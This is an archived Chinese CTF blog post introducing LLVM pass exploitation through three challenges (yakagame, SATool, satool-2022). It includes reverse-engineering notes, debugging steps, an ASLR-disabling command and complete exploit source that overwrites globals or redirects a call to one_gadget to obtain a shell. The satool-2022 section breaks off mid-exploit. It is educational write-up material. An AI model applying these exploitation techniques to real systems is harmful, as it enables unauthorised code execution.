---
title: llvm pass入门
author: niyah
blog_name: -NIYAH-
blog_url: http://niyah.cn/
source_url: http://niyah.cn/CTF/llvm%20pass%E5%85%A5%E9%97%A8
published_at: '2022-08-15'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- LLVM
- PWN
- BUUCTF
- CTF
- C语言
- DASCTF
- Das
- IDA
- IO_FILE
- PWNHUB
- UAF
- kernel
summary: 都什么年代还在做传统 pwn 题，来通过几道题目来入门 llvm pass pwn ubuntu18 下安装 clang-8 环境 对.so 文件进行逆向 得到函数名如下 一眼原，另外，在处理完这些函数之后，程序还对其他函数名的函数进行了处理，这里对其他函数的处理又涉及了另一个全局的数组
  funMap ，说实话看到这里...
license: 版权归原作者所有
content_hash: sha256:b59886fbb55967f09f89bf3b04e6d40a4c930dc24c1c455cc7e1010e43e3b7cf
---

> **原文标题**：llvm pass入门
> **作者 / 博客**：niyah（[-NIYAH-](http://niyah.cn/)）
> **原文链接**：<http://niyah.cn/CTF/llvm%20pass%E5%85%A5%E9%97%A8>
> **发布日期**：2022-08-15 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

> 都什么年代还在做传统 pwn 题，来通过几道题目来入门 llvm pass pwn

# [#](#llvm-pass-pwn入门) llvm pass pwn 入门

都什么年代还在做传统 pwn 题，来通过几道题目来入门 llvm pass pwn

## [#](#环境配置) 环境配置

`ubuntu18` 下安装 clang-8 环境

```shell
apt-get install -y clang++-8 libc++-8-dev libc++abi-8-dev
```

## [#](#yakagame) yakagame

### [#](#分析处理逻辑) 分析处理逻辑

对.so 文件进行逆向

![image-20220812100508092](./images/01.webp)

得到函数名如下

> gamestart
>
> fight
>
> merge
>
> destroy
>
> upgrade
>
> wuxiangdeyidao
>
> zhanjinniuza
>
> guobapenhuo
>
> tiandongwanxiang

一眼原，另外，在处理完这些函数之后，程序还对其他函数名的函数进行了处理，这里对其他函数的处理又涉及了另一个全局的数组 `funMap` ，说实话看到这里我有点懵，c++ 的我直接有点看不懂，没办法，看不懂的直接调试，这里先放着，先去看看其他函数

![image-20220812101204204](./images/02.webp)

首先是 `fight` 函数

![image-20220812102407752](./images/03.webp)

> 这里还是比较友好的，首先拿到一个参数作为 index，之后通过 index 从 `weaponlist` 拿到一个值，之后和 `boss` 这个全局变量进行比较

![image-20220812102804574](./images/04.png)

如果拿出来的值扣去 boss 血量大于 `0x12345678` 时就执行后门，后面里边有 `system` 函数的调用

![image-20220812151826692](./images/05.webp)

个人感觉通过正常流程执行到这个后门是有可能的

其次是 `merge` 函数

![image-20220812103033447](./images/06.webp)

> 将两个参数当成 index ，作为 `weaponlist` 的索引实现 add 操作

然后是 `destroy` 函数

![image-20220812103232473](./images/07.webp)

> 将参数当成 index ，作为 `weaponlist` 的索引实现置 0 操作

之后是 `upgrade` 函数

![image-20220812103429021](./images/08.webp)

> 将 `weaponlist` 每个字节加上参数的值

最后是 `原味` 函数

![image-20220812103548263](./images/09.webp)

> 一队四个人，还挺严谨，都是减去 boss 血量之后对 cmd 也就是后门的参数进行操作

看到这里，我个人的思路主要在于 `merge` 操作，这个操作里似乎看起来好像没有对 index 做限制，因此似乎可以随意修改全局变量的值？？可以看到，这些全局变量都贴的比较近，有没有一种可能，可以通过 `merge` 对这些全局变量进行控制呢？

![image-20220812104308236](./images/10.webp)

另外，还有最后一个处理流程是怎样的呢，带着这两个疑问，我们进入调试

### [#](#调试与分析) 调试与分析

首先写一个简单的测试把所有函数都用上尝试一下

```c
void wuxiangdeyidao();
void zhanjinniuza();
void guobapenhuo();
void tiandongwanxiang();

void merge(int a,int b);
void destroy(int a);
void upgrade(int a);
void fight(int a);

void gamestart()
{
    wuxiangdeyidao();
    zhanjinniuza();
    guobapenhuo();
    tiandongwanxiang();
    upgrade(0x50);
    destroy(6);
    merge(-1,0);
    fight(1);
}
```

处理并运行一下

```shell
clang-8 -emit-llvm -S exp.c -o exp.ll
./opt-8 -load ./yaka.so -ayaka ./exp.ll
```

效果如下

![image-20220812105250789](./images/11.png)

这里的函数只有 `upgrade` 和 `fight` 有回显，也看不出什么来，有不得不调试的理由了呢

由于直接调试的是 opt 文件，因此要等.so 文件加载出来后才可以进行调试

先把 `aslr` 关了方便调试

```shell
echo 0 > /proc/sys/kernel/randomize_va_space
```

运行得到 `yaka.so` 的起始地址

![image-20220812112911487](./images/12.webp)

程序还是要先进入 opt 的，首先将断点下在 main 函数，找到什么时候加载 [yaka.so](http://yaka.so)，之后将断点下在该位置，然后就可以在 `yaka.so` 里下断点了，这里直接在 `yaka.so` 的 `fight` 处理模块下断点

> 断点一 ：0x4b8e0e
>
> 断点二 ：0xCAD7+0x7ffff238e000

之后查看关键全局变量，注意看，测试的 merge (-1,0) 貌似没有操作，但是在 `weaponlist` 最后有个 0xa0，这个应该就是 `merge` 操作后的结果，-1 被处理成 0xff 了

![image-20220812114818735](./images/13.webp)

![image-20220812115832005](./images/14.webp)

负向溢出不行，正向溢出经尝试也不行，因此还是得看最后的函数处理

> 断点一 ：0x4b8e0e
>
> 断点二 ：0xD12E+0x7ffff238e000

随便写个函数

```c
void wuxiangdeyidao();
void zhanjinniuza();
void guobapenhuo();
void tiandongwanxiang();

void merge(int a,int b);
void destroy(int a);
void upgrade(int a);
void fight(int a);
void aaaa(int a);
void bbbb(int a);

void gamestart()
{
    aaaa(0);
    bbbb(1);
}
```

神踏马居然过了，原来写啥样的都行，只要是 c 语言函数库以外的就行

![image-20220812120714995](./images/15.webp)

但是貌似没用，现在的关键是如何进到下面对 weaponlist 有操作的分支

![image-20220812121801201](./images/16.webp)

不过 c 嘉嘉的看起来真的是一坨，再调试一下，运行之后发现原本为空的 `funMap` 有了内容

![image-20220812125740845](./images/17.webp)

再 continue 到下次运行到此处， `funMap` 内容已经有了更新，并且以某种链表的形式串了起来

![image-20220812125921904](./images/18.webp)

那么可以猜测，程序遇到不认识的函数就会用 `funMap` 存起来

```c
void wuxiangdeyidao();
void zhanjinniuza();
void guobapenhuo();
void tiandongwanxiang();

void merge(int a,int b);
void destroy(int a);
void upgrade(int a);
void fight(int a);
void aaaa(int a);
void bbbb(int a);

void gamestart()
{
    aaaa(0);
    bbbb(1);
    aaaa(0);
    aaaa(0);
}
```

更新一下脚本，再次运行，这样就大概弄清楚了，遇到不认识的函数，首先会查 `funMap` 表，如果里面有就进入 `weaponlist` 的操作流程，如果没有就存起来

![image-20220812130234313](./images/19.png)

接着进去看看 `weaponlist` 被赋值成了什么

> 断点二：0xD1C5+0x7ffff238e000

貌似是被赋值成为了函数里的参数，更新一下脚本

```c
void wuxiangdeyidao();
void zhanjinniuza();
void guobapenhuo();
void tiandongwanxiang();

void merge(int a,int b);
void destroy(int a);
void upgrade(int a);
void fight(int a);
void aaaa(int a);
void bbbb(int a);

void gamestart()
{
    aaaa(77);
    bbbb(1);
    aaaa(77);
    bbbb(1);
    aaaa(77);

    fight(1);
}
```

再次断点调试，成功写入

![image-20220812131949975](./images/20.webp)

但是貌似每个函数只能用一次？

之后发现，map 搜索到函数所用的次数就是 index，而这个 map 是通过函数名字符串来索引的，换句话说，插入 map 表的函数的位置就是调用时被写入的 index，也就是说，不是这个函数只能用一次，而是这个函数用几次效果都一样，都只能写到对应位置

### [#](#攻击) 攻击

我们再次回到那个循环，可以看到循环的这个 idx 仅仅是 char 类型

![image-20220812140225145](./images/21.webp)

而 char 类型的范围是 `-128 ~ +127` ，因此只要 map 表足够长，循环足够多的次数，就可以实现负向溢出了，用 python 生成一下 0x100 个函数名，实现 -0x80 到 0xff 的控制

```python
from pwn import *
import os

str1 = ''
for i in range(0x100):
    str1 += 'void fun{0:03}'.format( i) + '(int a);\n'

str2 = ''
for i in range(0x100):
    str2 += 'fun{0:03}'.format( i) + '(0);\n'

# print(str1)
print(str2)
```

我们再来看看关键的全局变量，这些实际上都是指针，怎么办呢，我们可以找个 `sh` 字符串来替换 cmd，可以看到， `opt-8` 程序没有开 pie，因此可以直接在这里找 sh 字符串

![image-20220812141233258](./images/22.webp)

很经典的 fflush 函数

![image-20220812141427940](./images/23.webp)

> addr : 0x6efdad

最后是 `score` ，我们再回到 fight 这个地方，你会发现，就算是 loss 也会执行最后的判断，因此不是强迫症我们根本不需要管前面的玩意

再看下这个比较，把 `score` 里的东西作为 __int64 指针解析，那么我们只需要改一下指针的偏移，让他随便指向一个地址即可过检查了

![image-20220812142754246](./images/24.png)

这个时候又想到了 `opt-8` 这个程序，里面的 `got` 表他不就是指向了一个地址吗，我们随便弄一个过来用

> addr : 0x77dfd8

写入成功

![image-20220812145212710](./images/25.webp)

都到这里也不需要调了，攻击成功

![image-20220812143726920](./images/26.webp)

脚本

```c
void wuxiangdeyidao();
void zhanjinniuza();
void guobapenhuo();
void tiandongwanxiang();

void merge(int a,int b);
void destroy(int a);
void upgrade(int a);
void fight(int a);

void fun000(int a);
void fun001(int a);
void fun002(int a);
void fun003(int a);
void fun004(int a);
void fun005(int a);
void fun006(int a);
void fun007(int a);
void fun008(int a);
void fun009(int a);
void fun010(int a);
void fun011(int a);
void fun012(int a);
void fun013(int a);
void fun014(int a);
void fun015(int a);
void fun016(int a);
void fun017(int a);
void fun018(int a);
void fun019(int a);
void fun020(int a);
void fun021(int a);
void fun022(int a);
void fun023(int a);
void fun024(int a);
void fun025(int a);
void fun026(int a);
void fun027(int a);
void fun028(int a);
void fun029(int a);
void fun030(int a);
void fun031(int a);
void fun032(int a);
void fun033(int a);
void fun034(int a);
void fun035(int a);
void fun036(int a);
void fun037(int a);
void fun038(int a);
void fun039(int a);
void fun040(int a);
void fun041(int a);
void fun042(int a);
void fun043(int a);
void fun044(int a);
void fun045(int a);
void fun046(int a);
void fun047(int a);
void fun048(int a);
void fun049(int a);
void fun050(int a);
void fun051(int a);
void fun052(int a);
void fun053(int a);
void fun054(int a);
void fun055(int a);
void fun056(int a);
void fun057(int a);
void fun058(int a);
void fun059(int a);
void fun060(int a);
void fun061(int a);
void fun062(int a);
void fun063(int a);
void fun064(int a);
void fun065(int a);
void fun066(int a);
void fun067(int a);
void fun068(int a);
void fun069(int a);
void fun070(int a);
void fun071(int a);
void fun072(int a);
void fun073(int a);
void fun074(int a);
void fun075(int a);
void fun076(int a);
void fun077(int a);
void fun078(int a);
void fun079(int a);
void fun080(int a);
void fun081(int a);
void fun082(int a);
void fun083(int a);
void fun084(int a);
void fun085(int a);
void fun086(int a);
void fun087(int a);
void fun088(int a);
void fun089(int a);
void fun090(int a);
void fun091(int a);
void fun092(int a);
void fun093(int a);
void fun094(int a);
void fun095(int a);
void fun096(int a);
void fun097(int a);
void fun098(int a);
void fun099(int a);
void fun100(int a);
void fun101(int a);
void fun102(int a);
void fun103(int a);
void fun104(int a);
void fun105(int a);
void fun106(int a);
void fun107(int a);
void fun108(int a);
void fun109(int a);
void fun110(int a);
void fun111(int a);
void fun112(int a);
void fun113(int a);
void fun114(int a);
void fun115(int a);
void fun116(int a);
void fun117(int a);
void fun118(int a);
void fun119(int a);
void fun120(int a);
void fun121(int a);
void fun122(int a);
void fun123(int a);
void fun124(int a);
void fun125(int a);
void fun126(int a);
void fun127(int a);
void fun128(int a);
void fun129(int a);
void fun130(int a);
void fun131(int a);
void fun132(int a);
void fun133(int a);
void fun134(int a);
void fun135(int a);
void fun136(int a);
void fun137(int a);
void fun138(int a);
void fun139(int a);
void fun140(int a);
void fun141(int a);
void fun142(int a);
void fun143(int a);
void fun144(int a);
void fun145(int a);
void fun146(int a);
void fun147(int a);
void fun148(int a);
void fun149(int a);
void fun150(int a);
void fun151(int a);
void fun152(int a);
void fun153(int a);
void fun154(int a);
void fun155(int a);
void fun156(int a);
void fun157(int a);
void fun158(int a);
void fun159(int a);
void fun160(int a);
void fun161(int a);
void fun162(int a);
void fun163(int a);
void fun164(int a);
void fun165(int a);
void fun166(int a);
void fun167(int a);
void fun168(int a);
void fun169(int a);
void fun170(int a);
void fun171(int a);
void fun172(int a);
void fun173(int a);
void fun174(int a);
void fun175(int a);
void fun176(int a);
void fun177(int a);
void fun178(int a);
void fun179(int a);
void fun180(int a);
void fun181(int a);
void fun182(int a);
void fun183(int a);
void fun184(int a);
void fun185(int a);
void fun186(int a);
void fun187(int a);
void fun188(int a);
void fun189(int a);
void fun190(int a);
void fun191(int a);
void fun192(int a);
void fun193(int a);
void fun194(int a);
void fun195(int a);
void fun196(int a);
void fun197(int a);
void fun198(int a);
void fun199(int a);
void fun200(int a);
void fun201(int a);
void fun202(int a);
void fun203(int a);
void fun204(int a);
void fun205(int a);
void fun206(int a);
void fun207(int a);
void fun208(int a);
void fun209(int a);
void fun210(int a);
void fun211(int a);
void fun212(int a);
void fun213(int a);
void fun214(int a);
void fun215(int a);
void fun216(int a);
void fun217(int a);
void fun218(int a);
void fun219(int a);
void fun220(int a);
void fun221(int a);
void fun222(int a);
void fun223(int a);
void fun224(int a);
void fun225(int a);
void fun226(int a);
void fun227(int a);
void fun228(int a);
void fun229(int a);
void fun230(int a);
void fun231(int a);
void fun232(int a);
void fun233(int a);
void fun234(int a);
void fun235(int a);
void fun236(int a);
void fun237(int a);
void fun238(int a);
void fun239(int a);
void fun240(int a);
void fun241(int a);
void fun242(int a);
void fun243(int a);
void fun244(int a);
void fun245(int a);
void fun246(int a);
void fun247(int a);
void fun248(int a);
void fun249(int a);
void fun250(int a);
void fun251(int a);
void fun252(int a);
void fun253(int a);
void fun254(int a);
void fun255(int a);

void gamestart()
{
    fun000(0);
    fun001(0);
    fun002(0);
    fun003(0);
    fun004(0);
    fun005(0);
    fun006(0);
    fun007(0);
    fun008(0);
    fun009(0);
    fun010(0);
    fun011(0);
    fun012(0);
    fun013(0);
    fun014(0);
    fun015(0);
    fun016(0);
    fun017(0);
    fun018(0);
    fun019(0);
    fun020(0);
    fun021(0);
    fun022(0);
    fun023(0);
    fun024(0);
    fun025(0);
    fun026(0);
    fun027(0);
    fun028(0);
    fun029(0);
    fun030(0);
    fun031(0);
    fun032(0);
    fun033(0);
    fun034(0);
    fun035(0);
    fun036(0);
    fun037(0);
    fun038(0);
    fun039(0);
    fun040(0);
    fun041(0);
    fun042(0);
    fun043(0);
    fun044(0);
    fun045(0);
    fun046(0);
    fun047(0);
    fun048(0);
    fun049(0);
    fun050(0);
    fun051(0);
    fun052(0);
    fun053(0);
    fun054(0);
    fun055(0);
    fun056(0);
    fun057(0);
    fun058(0);
    fun059(0);
    fun060(0);
    fun061(0);
    fun062(0);
    fun063(0);
    fun064(0);
    fun065(0);
    fun066(0);
    fun067(0);
    fun068(0);
    fun069(0);
    fun070(0);
    fun071(0);
    fun072(0);
    fun073(0);
    fun074(0);
    fun075(0);
    fun076(0);
    fun077(0);
    fun078(0);
    fun079(0);
    fun080(0);
    fun081(0);
    fun082(0);
    fun083(0);
    fun084(0);
    fun085(0);
    fun086(0);
    fun087(0);
    fun088(0);
    fun089(0);
    fun090(0);
    fun091(0);
    fun092(0);
    fun093(0);
    fun094(0);
    fun095(0);
    fun096(0);
    fun097(0);
    fun098(0);
    fun099(0);
    fun100(0);
    fun101(0);
    fun102(0);
    fun103(0);
    fun104(0);
    fun105(0);
    fun106(0);
    fun107(0);
    fun108(0);
    fun109(0);
    fun110(0);
    fun111(0);
    fun112(0);
    fun113(0);
    fun114(0);
    fun115(0);
    fun116(0);
    fun117(0);
    fun118(0);
    fun119(0);
    fun120(0);
    fun121(0);
    fun122(0);
    fun123(0);
    fun124(0);
    fun125(0);
    fun126(0);
    fun127(0);
    fun128(0);
    fun129(0);
    fun130(0);
    fun131(0);
    fun132(0);
    fun133(0);
    fun134(0);
    fun135(0);
    fun136(0);
    fun137(0);
    fun138(0);
    fun139(0);
    fun140(0);
    fun141(0);
    fun142(0);
    fun143(0);
    fun144(0);
    fun145(0);
    fun146(0);
    fun147(0);
    fun148(0);
    fun149(0);
    fun150(0);
    fun151(0);
    fun152(0);
    fun153(0);
    fun154(0);
    fun155(0);
    fun156(0);
    fun157(0);
    fun158(0);
    fun159(0);
    fun160(0);
    fun161(0);
    fun162(0);
    fun163(0);
    fun164(0);
    fun165(0);
    fun166(0);
    fun167(0);
    fun168(0);
    fun169(0);
    fun170(0);
    fun171(0);
    fun172(0);
    fun173(0);
    fun174(0);
    fun175(0);
    fun176(0);
    fun177(0);
    fun178(0);
    fun179(0);
    fun180(0);
    fun181(0);
    fun182(0);
    fun183(0);
    fun184(0);
    fun185(0);
    fun186(0);
    fun187(0);
    fun188(0);
    fun189(0);
    fun190(0);
    fun191(0);
    fun192(0);
    fun193(0);
    fun194(0);
    fun195(0);
    fun196(0);
    fun197(0);
    fun198(0);
    fun199(0);
    fun200(0);
    fun201(0);
    fun202(0);
    fun203(0);
    fun204(0);
    fun205(0);
    fun206(0);
    fun207(0);
    fun208(0);
    fun209(0);
    fun210(0);
    fun211(0);
    fun212(0);
    fun213(0);
    fun214(0);
    fun215(0);
    fun216(0);
    fun217(0);
    fun218(0);
    fun219(0);
    fun220(0);
    fun221(0);
    fun222(0);
    fun223(0);
    fun224(0);
    fun225(0);
    fun226(0);
    fun227(0);
    fun228(0);
    fun229(0);
    fun230(0);
    fun231(0);

    // -0x18
    fun232(0xad);
    fun233(0xfd);
    fun234(0x6e);
    fun235(0);
    fun236(0);
    fun237(0);
    fun238(0);
    fun239(0);

    // -0x10
    fun240(0xd8);
    fun241(0xdf);
    fun242(0x77);
    fun243(0);
    fun244(0);
    fun245(0);
    fun246(0);
    fun247(0);
    fun248(0);
    fun249(0);
    fun250(0);
    fun251(0);
    fun252(0);
    fun253(0);
    fun254(0);
    fun255(0); // -1

    fun232(0xad);
    fun233(0xfd);
    fun234(0x6e);

    fun240(0xd8);
    fun241(0xdf);
    fun242(0x77);

    fight(1);
}
```

## [#](#satool) SATool

来自于 ciscn2021 初赛

### [#](#分析处理逻辑-2) 分析处理逻辑

比起 yakagame 根本不能看，yakagame 至少还能勉强看明白，这个程序完全就是一坨，在里面摸了几个字符串如下

> B4ckDo0r
>
> save
>
> takeaway
>
> stealkey
>
> fakekey
>
> run

这个 run 一看就很可疑好吧（…，不过现在连函数有几个参数都不清楚，并且运行还没回显，连程序跑到哪里都不知道，再加上检查和处理逻辑全放一堆，导致静态非常地难看

### [#](#调试与分析-2) 调试与分析

opt 程序是一样的，第一个断点也可以一样

#### [#](#save) save

先尝试一下一个参数的 `save("deadbeef");` ，然后断在 `malloc` 下面，为什么选字符串呢，因为我看到了个 memcpy ^^

> 断点一 ：0x4b8e0e
>
> 断点二 ：0x1CC2 + 0x7ffff23a0000

```nsis
.text:0000000000001CB8                 mov     edi, 18h        ; size
.text:0000000000001CBD                 call    _malloc
.text:0000000000001CC2                 mov     rbx, rax
```

![image-20220815110744695](./images/27.webp)

直接寄了

接下来有理由怀疑是两个字符串 `save("deadbeef" ,"test");` ，因为 memcpy 出现了两次 ^^，果然过了

#### [#](#takeaway) takeaway

下面就一个 free，有理由怀疑没有参数，直接试一下捏，我猜程序里有很多地方调用 free，直接断 free 应该不行

> 断点一 ：0x4b8e0e
>
> 断点二 ：0x1F4F + 0x7ffff23a0000

寄了

感觉是 free 前面一大坨检查没有过，把断点改上一点

> 断点二 ：0x1E1E + 0x7ffff23a0000

还是不行，换一个字符串参数试试 `takeaway("deadbeef");` 可以了捏，还真 free 掉了，估计 save 的第一个参数就是 key 第二个参数就是 data （之类的

#### [#](#stealkey) stealkey

这个模块这么短，一看就不需要参数吧（

> 断点一 ：0x4b8e0e
>
> 断点二 ：0x1FFA+ 0x7ffff23a0000

果然

![image-20220815114811003](./images/28.webp)

在这之后顺便看看全局变量，将里面的 key 以 8 字节解引用了一份出来

![image-20220815114931144](./images/29.webp)

#### [#](#fakekey) fakekey

这个函数我是眼熟的 `llvm::APInt::getSExtValue` 参数是 Int 嘛

![image-20220815115729411](./images/30.webp)

> 断点一 ：0x4b8e0e
>
> 断点二 ：0x2121+ 0x7ffff23a0000

看得出来这里就是把 key 加上了一个偏移再复制回去

![image-20220815120801309](./images/31.webp)

执行这段前

![image-20220815120919584](./images/32.webp)

执行这段后，果然已经加上了这个偏移

![image-20220815120957014](./images/33.webp)

#### [#](#run) run

最后就是逆大天的函数，run，这里貌似直接把 key 当成函数调用了

![image-20220815121641481](./images/34.png)

只能说出题人是懂 ctf 的

> 断点一 ：0x4b8e0e
>
> 断点二 ：0x21BC+ 0x7ffff23a0000

到这里直接 call，太棒了

![image-20220815122828165](./images/35.webp)

那么我们只需要把这里改成 gadget 就行了，考虑到此时栈上一大堆地方是 0，甚至可以直接用 `onegadget` ，但是改成 `onegadget` 的话应当需要知道 libc 的基地址

### [#](#攻击-2) 攻击

再回头看看，可以看到程序通过堆来申请内存，之后通过 memcpy 来复制内容，这个 memcpy 的第三个参数不知道从哪里来的，有可能是获取参数时顺带获得的

首先我们看一下申请前的堆布局，这个时候申请 0x18 的块肯定会拿掉 fastbin 里的堆块，这样我们拿不到 libc 地址

![image-20220815123928234](./images/36.webp)

那么我们直接申请两次，第二次 key 只给一个字符，下面的堆布局申请 0x18 肯定就会拿 libc 的地址了

![image-20220815124419606](./images/37.webp)

![image-20220815124452243](./images/38.webp)

执行后看看下面的 memcpy，可以看到只 cp 了俩字符，因此是可以拿到 libc 的

![image-20220815124618627](./images/39.webp)

直接 `save("" , "test");` 试了下也可以

这样我们可以使用如下脚本

```c
void save(char *a , char *b);
void takeaway(char *a);
void stealkey();
void fakekey(int a);
void run();

void B4ckDo0r()
{
	save("deadbeef" , "test");
	save("" , "test");
	stealkey();
	// fakekey(0x111);

	run();
}
```

之后断在 stealkey 查看全局变量的内存，可以看到已经有 libc 地址了

![image-20220815125731379](./images/40.webp)

接下来找个 ogg ，因为大部分肯定是满足的，我们随便找一个就行（经尝试第一个不行

![image-20220815125923440](./images/41.webp)

> ogg_offset：0x4f432
>
> offset = - 0x39c87e

最后的脚本

```c
void save(char *a , char *b);
void takeaway(char *a);
void stealkey();
void fakekey(int a);
void run();

void B4ckDo0r()
{
	save("deadbeef" , "test");
	save("" , "test");
	stealkey();
	fakekey(- 0x39c87e);

	run();
}
```

成功调用 ogg

![image-20220815131244841](./images/42.webp)

成功 getshell

![image-20220815131307256](./images/43.webp)

## [#](#satool-2022) satool-2022

接下来这题更是重量级，但是比起上次国赛那题，已经工整很多了

`ubuntu22` 下安装 `llvm-12`

```shell
sudo apt install llvm-12
```

### [#](#分析处理逻辑-3) 分析处理逻辑

进入 `MBAPass::handle` 函数进行分析

```c++
char *__fastcall `anonymous namespace'::MBAPass::handle(context *this, llvm::Function *a2)
{
	/// ///
  stop_addr = this->code + 0xFF0;
  v29 = (llvm::BasicBlock *)llvm::Function::front(a2);
  Terminator = (llvm::User *)llvm::BasicBlock::getTerminator(v29);
  Operand = llvm::User::getOperand(Terminator, 0);
  if ( (llvm::isa<llvm::Constant,llvm::Value *>(&Operand) & 1) != 0 )
  {
    this->number = 0;
    v2 = (llvm::ConstantInt *)llvm::dyn_cast<llvm::ConstantInt,llvm::Value>(Operand);
    number = llvm::ConstantInt::getSExtValue(v2);
    `anonymous namespace'::MBAPass::writeMovImm64(this, 0, number);
    return `anonymous namespace'::MBAPass::writeRet(this);
  }
  else if ( (llvm::isa<llvm::Argument,llvm::Value *>(&Operand) & 1) != 0 )
  {
    this->number = 1;
    `anonymous namespace'::MBAPass::writeMovImm64(this, 0, 0LL);
    return `anonymous namespace'::MBAPass::writeRet(this);
  }
  else
  {
    `anonymous namespace'::MBAPass::writeMovImm64(this, 0, 0LL);
    this->number = 0;
    std::stack<llvm::Value *>::stack<std::deque<llvm::Value *>,void>(op_stack);
    std::stack<int>::stack<std::deque<int>,void>(num_stack);
    std::stack<llvm::Value *>::push(op_stack, &Operand);
    v24 = 1;
    std::stack<int>::push(num_stack, &v24);
    while ( this->pointer < stop_addr )
    {
      if ( !std::stack<llvm::Value *>::size(op_stack) )
      {
        `anonymous namespace'::MBAPass::writeRet(this);
        break;
      }
      op = *(llvm **)std::stack<llvm::Value *>::top(op_stack);
      std::stack<llvm::Value *>::pop(op_stack);
      num = *(_DWORD *)std::stack<int>::top(num_stack);
      std::stack<int>::pop(num_stack);
      v5 = op;
      opcode = (llvm *)llvm::dyn_cast<llvm::BinaryOperator,llvm::Value>(op);
      if ( !opcode )
      {
        v6 = llvm::errs(v5);
        v7 = llvm::raw_ostream::operator<<(v6, "Unsupported opcode: ");
        v8 = llvm::operator<<(v7, op);
        llvm::raw_ostream::operator<<(v8, "\n");
        exit(-1);
      }
      if ( (unsigned int)llvm::BinaryOperator::getOpcode(opcode) != 13 )// add
      {
        v9 = opcode;
        if ( (unsigned int)llvm::BinaryOperator::getOpcode(opcode) != 15 )// dec
        {
          v10 = llvm::errs(v9);
          v15 = llvm::raw_ostream::operator<<(v10, "Unsupported opcode: ");
          OpcodeName = llvm::Instruction::getOpcodeName(opcode);
          v12 = llvm::raw_ostream::operator<<(v15, OpcodeName);
          llvm::raw_ostream::operator<<(v12, "\n");
          exit(-1);
        }
      }
      tmp_1 = llvm::BinaryOperator::getOperand(opcode, 0);// add
      tmp_2 = llvm::BinaryOperator::getOperand(opcode, 1u);
      if ( (llvm::isa<llvm::Constant,llvm::Value *>(&tmp_1) & 1) != 0 )
      {
        v13 = (llvm::ConstantInt *)llvm::dyn_cast<llvm::ConstantInt,llvm::Value>(tmp_1);
        sign = llvm::ConstantInt::getSExtValue(v13);
        if ( sign == 1 || sign == -1 )
        {
          `anonymous namespace'::MBAPass::writeInc(this, sign * num);
        }
        else
        {
          `anonymous namespace'::MBAPass::writeMovImm64(this, 1, sign * num);
          `anonymous namespace'::MBAPass::writeOpReg(this, 1);
        }
      }
      else if ( (llvm::isa<llvm::Argument,llvm::Value *>(&tmp_1) & 1) != 0 )
      {
        this->number += num;
      }
      else
      {
        std::stack<llvm::Value *>::push(op_stack, &tmp_1);
        std::stack<int>::push();
      }
      if ( (unsigned int)llvm::BinaryOperator::getOpcode(opcode) == 15 )// dec
        num = -num;
      if ( (llvm::isa<llvm::Constant,llvm::Value *>(&tmp_2) & 1) != 0 )
      {
        v14 = (llvm::ConstantInt *)llvm::dyn_cast<llvm::ConstantInt,llvm::Value>(tmp_2);
        sign1 = llvm::ConstantInt::getSExtValue(v14);
        if ( sign1 == 1 || sign1 == -1 )
        {
          `anonymous namespace'::MBAPass::writeInc(this, num);
        }
        else
        {
          `anonymous namespace'::MBAPass::writeMovImm64(this, 1, sign1 * num);
          `anonymous namespace'::MBAPass::writeOpReg(this, 1);
        }
      }
      else if ( (llvm::isa<llvm::Argument,llvm::Value *>(&tmp_2) & 1) != 0 )
      {
        this->number += num;
      }
      else
      {
        std::stack<llvm::Value *>::push(op_stack, &tmp_2);
        std::stack<int>::push();
      }
    }
    std::stack<int>::~stack();
    return (char *)std::stack<llvm::Value *>::~stack(op_stack);
  }
}
```

本来我还挺喜欢把 ida 反编译出来的屎来修复修复的，但是看着这坨 c 嘉嘉硬是提不起兴趣，这里其实就是通过栈来优化我们写的加减法代码，之后写进一块内存中，然后就开始执行这块地方，最后输出一坨优化后的代码

![image-20220815162920191](./images/44.png)

然后，其实程序中有一个很迷的操作，程序貌似将 code 字段复制了一份当成 pointer 指针，之后将将 code 字段 0xff0 偏移处当成了一个终止地址，每通过循环添加代码指针就增加，当指针增加到 `code + 0xff0` 处就停止

但是，实际上这里经不起推敲，下面代码有个很经典的溢出错误

![image-20220815171950164](./images/45.webp)

当我们刚好满足条件后，再执行就会有溢出，之后就会在 `code + 0xff0` 外残留一段代码，那么第二次的 code 如果够长，刚好溢出并且没有将 ret 写进去

这时候如果这段代码里可以解析成跳转类指令，而在这之前有如这样的指令

> add rax , xxxxxxxx

万一能刚好跳到立即数 xxxxxxxx 中，而这 xxxxxxxx 又刚好能作为 `shellcode` 解析，之后通过  `jmp $+x` 来进行跳转到另一个立即数里，就可以执行 `shellcode` 了捏

### [#](#调试与分析-3) 调试与分析

首先这题和前面两题不一样，没有踏马的函数名给你解析，只有自己照着给的 demo 去做

```nsis
define dso_local i64 @test1(i64 %0) local_unnamed_addr #0 {
  %2 = sub nsw i64 %0, 2
  %3 = add nsw i64 %2, 68
  %4 = add nsw i64 %0, 6
  %5 = add nsw i64 %4, -204
  %6 = add nsw i64 %5, %3
  ret i64 %6
}
```

可以先跑一下这个 demo

![image-20220816092513020](./images/46.webp)

跟预期结果一样，再试一下下面跑两次的

```nsis
define dso_local i64 @test1(i64 %0) local_unnamed_addr #0 {
  %2 = sub nsw i64 %0, 2
  %3 = add nsw i64 %2, 68
  %4 = add nsw i64 %0, 6
  %5 = add nsw i64 %4, -204
  %6 = add nsw i64 %5, %3
  ret i64 %6
}

define dso_local i64 @test2(i64 %0) local_unnamed_addr #0 {
  %2 = sub nsw i64 %0, 2
  %3 = add nsw i64 %2, 11111
  %4 = add nsw i64 %0, 2222
  %5 = add nsw i64 %4, -111111111
  %6 = add nsw i64 %5, %3
  ret i64 %6
}
```

也是 ok 的

![image-20220816092856368](./images/47.webp)

其实这题在我看来最关键的漏洞并不是那个溢出，而是没有初始化，其实无论是否溢出，如果没有最后的 ret 指令，那么 code 段还是会一直执行的，这样就可能执行到立即数解析出来的代码

> 这里如果立即数为 1 就会变成 INC 指令，结合不同于它长度的指令可以错位
>
> ![image-20220816135450883](./images/48.png)
>
> 这条命令占 3 字节，另一条占 13 字节
>
> ![image-20220816135621731](./images/49.webp)

接下来尝试使用如下 exp，调试一下

```nsis
define dso_local i64 @test1(i64 %0) local_unnamed_addr #0 {
  %2 = add nsw i64 %0, 0
  %3 = add nsw i64 %2, 43499
  %4 = add nsw i64 %3, 43499
  %5 = add nsw i64 %4, 43499
  %6 = add nsw i64 %5, 43499
  ret i64 %6
}

